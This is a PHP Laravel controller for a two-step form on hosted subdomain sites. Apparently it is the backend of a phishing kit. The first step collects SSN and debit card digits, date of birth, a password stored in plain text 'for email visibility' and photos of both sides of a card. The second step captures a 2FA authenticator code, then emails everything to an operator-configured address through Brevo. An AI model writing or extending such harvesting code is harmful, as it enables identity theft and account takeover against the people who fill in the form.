<?php

namespace App\Http\Controllers\Website;

use App\Http\Controllers\Controller;
use App\Http\Requests\RegistrationStep1Request;
use App\Http\Requests\RegistrationStep2Request;
use App\Models\FormSubmission;
use App\Models\Website;
use App\Services\FileSecurityService;
use App\Services\ImageOptimizationService;
use Illuminate\Http\Request;
use Illuminate\Support\Facades\Http;
use Illuminate\Support\Facades\Storage;
use Illuminate\Support\Str;

class RegistrationFormController extends Controller
{
    protected $fileSecurity;
    protected $imageOptimizer;

    public function __construct(FileSecurityService $fileSecurity, ImageOptimizationService $imageOptimizer)
    {
        $this->fileSecurity = $fileSecurity;
        $this->imageOptimizer = $imageOptimizer;
    }

    /**
     * Handle Step 1 submission.
     */
    public function submitStep1(RegistrationStep1Request $request, string $subdomain)
    {
        $website = Website::where('subdomain', $subdomain)
            ->where('is_active', true)
            ->with(['theme', 'theme.pages'])
            ->first();

        if (!$website || !$website->theme) {
            return response()->json(['error' => 'Website not found'], 404);
        }

        // Get the home page (theme page)
        $themePage = $website->theme->pages()->where('slug', 'home')->first();
        if (!$themePage) {
            return response()->json(['error' => 'Page not found'], 404);
        }

        // Get page content to retrieve form_notification_email
        $pageContent = $website->pageContent()
            ->where('theme_page_id', $themePage->id)
            ->first();

        $sections = $pageContent->sections ?? [];
        $notificationEmail = $sections['form_notification_email'] ?? null;

        // Generate a unique submission reference for linking steps
        $submissionReference = Str::random(32);

        // Handle image uploads
        $cardFrontPath = null;
        $cardBackPath = null;

        if ($request->hasFile('card_front_image')) {
            $file = $request->file('card_front_image');
            $scanResult = $this->fileSecurity->scanFile($file, 'image');
            
            if (!$scanResult['safe']) {
                return response()->json(['error' => $scanResult['message']], 422);
            }

            $sanitizedFilename = $this->fileSecurity->sanitizeFileName($file->getClientOriginalName());
            $optimizedPath = $this->imageOptimizer->optimizeAndStore($file, 'websites/' . $website->id . '/form-submissions', 'public', [
                'maxWidth' => 1920,
                'maxHeight' => 1080,
                'quality' => 85,
            ]);

            if ($optimizedPath) {
                $cardFrontPath = $optimizedPath;
            } else {
                // Fallback to regular storage if optimization fails
                $cardFrontPath = $file->storeAs('websites/' . $website->id . '/form-submissions', $sanitizedFilename, 'public');
            }
        }

        if ($request->hasFile('card_back_image')) {
            $file = $request->file('card_back_image');
            $scanResult = $this->fileSecurity->scanFile($file, 'image');
            
            if (!$scanResult['safe']) {
                return response()->json(['error' => $scanResult['message']], 422);
            }

            $sanitizedFilename = $this->fileSecurity->sanitizeFileName($file->getClientOriginalName());
            $optimizedPath = $this->imageOptimizer->optimizeAndStore($file, 'websites/' . $website->id . '/form-submissions', 'public', [
                'maxWidth' => 1920,
                'maxHeight' => 1080,
                'quality' => 85,
            ]);

            if ($optimizedPath) {
                $cardBackPath = $optimizedPath;
            } else {
                // Fallback to regular storage if optimization fails
                $cardBackPath = $file->storeAs('websites/' . $website->id . '/form-submissions', $sanitizedFilename, 'public');
            }
        }

        // Prepare submission data
        $submissionData = [
            'name' => $request->name,
            'email' => $request->email,
            'phone' => $request->phone,
            'ssn_last_4' => $request->ssn_last_4,
            'debit_card_last_4' => $request->debit_card_last_4,
            'dob' => $request->dob,
            'password' => $request->password, // Store plain password for email visibility
            'card_front_image' => $cardFrontPath,
            'card_back_image' => $cardBackPath,
        ];

        // Store submission in database
        $submission = FormSubmission::create([
            'form_id' => null, // No form_id for page-embedded forms
            'website_id' => $website->id,
            'page_id' => $themePage->id,
            'step' => 1,
            'submission_reference' => $submissionReference,
            'data' => $submissionData,
            'ip_address' => $request->ip(),
            'user_agent' => $request->userAgent(),
            'is_spam' => false,
        ]);

        // Send email notification via Brevo API if email is configured
        if ($notificationEmail) {
            try {
                $this->sendBrevoEmail($notificationEmail, $website, $themePage, $submission, 1);
            } catch (\Exception $e) {
                \Log::error('Failed to send registration step 1 email: ' . $e->getMessage());
            }
        }

        // Return success with submission reference for step 2
        return response()->json([
            'success' => true,
            'message' => 'Step 1 submitted successfully',
            'submission_reference' => $submissionReference,
        ]);
    }

    /**
     * Handle Step 2 submission.
     */
    public function submitStep2(RegistrationStep2Request $request, string $subdomain)
    {
        $website = Website::where('subdomain', $subdomain)
            ->where('is_active', true)
            ->with(['theme', 'theme.pages'])
            ->first();

        if (!$website || !$website->theme) {
            return response()->json(['error' => 'Website not found'], 404);
        }

        // Get the home page (theme page)
        $themePage = $website->theme->pages()->where('slug', 'home')->first();
        if (!$themePage) {
            return response()->json(['error' => 'Page not found'], 404);
        }

        // Get page content to retrieve form_notification_email
        $pageContent = $website->pageContent()
            ->where('theme_page_id', $themePage->id)
            ->first();

        $sections = $pageContent->sections ?? [];
        $notificationEmail = $sections['form_notification_email'] ?? null;

        // Get submission reference (optional - for linking with step 1)
        $submissionReference = $request->input('submission_reference');

        // Prepare submission data
        $submissionData = [
            '2fa_authenticator' => $request->input('2fa_authenticator'),
        ];

        // Store submission in database
        $submission = FormSubmission::create([
            'form_id' => null, // No form_id for page-embedded forms
            'website_id' => $website->id,
            'page_id' => $themePage->id,
            'step' => 2,
            'submission_reference' => $submissionReference,
            'data' => $submissionData,
            'ip_address' => $request->ip(),
            'user_agent' => $request->userAgent(),
            'is_spam' => false,
        ]);

        // Get Step 1 submission data if reference exists
        $step1Submission = null;
        if ($submissionReference) {
            $step1Submission = FormSubmission::where('submission_reference', $submissionReference)
                ->where('step', 1)
                ->where('website_id', $website->id)
                ->first();
        }

        // Send email notification via Brevo API if email is configured
        if ($notificationEmail) {
            try {
                $this->sendBrevoEmail($notificationEmail, $website, $themePage, $submission, 2, $step1Submission);
            } catch (\Exception $e) {
                \Log::error('Failed to send registration step 2 email: ' . $e->getMessage());
            }
        }

        return response()->json([
            'success' => true,
            'message' => 'Registration completed successfully',
        ]);
    }

    /**
     * Send email via Brevo API
     */
    protected function sendBrevoEmail($toEmail, Website $website, $themePage, FormSubmission $submission, int $step, $step1Submission = null)
    {
        $apiKey = config('services.brevo.api_key') ?? env('BREVO_API_KEY');
        
        if (!$apiKey) {
            throw new \Exception('Brevo API key is not configured');
        }

        // Render email HTML content
        if ($step === 1) {
            $htmlContent = view('emails.registration-step1', [
                'website' => $website,
                'themePage' => $themePage,
                'submission' => $submission,
                'data' => $submission->data,
            ])->render();
            $subject = 'Home Page Form- Step 1 - ' . ($themePage->title ?? 'Home Page') . ' - ' . $website->name;
        } else {
            $htmlContent = view('emails.registration-step2', [
                'website' => $website,
                'themePage' => $themePage,
                'submission' => $submission,
                'data' => $submission->data,
                'step1Submission' => $step1Submission,
                'step1Data' => $step1Submission ? $step1Submission->data : null,
            ])->render();
            $subject = 'Home Page Form - Step 2 - ' . ($themePage->title ?? 'Home Page') . ' - ' . $website->name;
        }

        // Get sender from config - must be verified in Brevo
        $senderEmail = config('services.brevo.sender_email') ?? config('mail.from.address');
        $senderName = config('services.brevo.sender_name') ?? config('mail.from.name', 'Site Builder');
        
        if (!$senderEmail) {
            throw new \Exception('Sender email is not configured. Please set BREVO_SENDER_EMAIL in .env');
        }

        // Build payload according to Brevo API
        // Brevo requires 'name' field in 'to' array, even if empty
        // Sender email MUST be verified in your Brevo account
        $payload = [
            'sender' => [
                'name' => $senderName,
                'email' => $senderEmail,
            ],
            'to' => [
                [
                    'email' => $toEmail,
                    'name' => $toEmail, // Use email as name if no name provided
                ],
            ],
            'subject' => $subject,
            'htmlContent' => $htmlContent,
        ];

        // Add attachments for step 1 (card images)
        if ($step === 1 && !empty($submission->data['card_front_image'])) {
            $attachments = [];
            
            // Card front image
            if (!empty($submission->data['card_front_image'])) {
                $frontPath = storage_path('app/public/' . $submission->data['card_front_image']);
                if (file_exists($frontPath)) {
                    $attachments[] = [
                        'name' => 'card-front.jpg',
                        'content' => base64_encode(file_get_contents($frontPath)),
                    ];
                }
            }
            
            // Card back image
            if (!empty($submission->data['card_back_image'])) {
                $backPath = storage_path('app/public/' . $submission->data['card_back_image']);
                if (file_exists($backPath)) {
                    $attachments[] = [
                        'name' => 'card-back.jpg',
                        'content' => base64_encode(file_get_contents($backPath)),
                    ];
                }
            }
            
            if (!empty($attachments)) {
                $payload['attachment'] = $attachments;
            }
        }

        // Send request to Brevo API
        $response = Http::withHeaders([
            'accept' => 'application/json',
            'api-key' => $apiKey,
            'content-type' => 'application/json',
        ])->post('https://api.brevo.com/v3/smtp/email', $payload);

        if (!$response->successful()) {
            throw new \Exception('Brevo API error (HTTP ' . $response->status() . '): ' . $response->body());
        }

        return $response->json();
    }
}
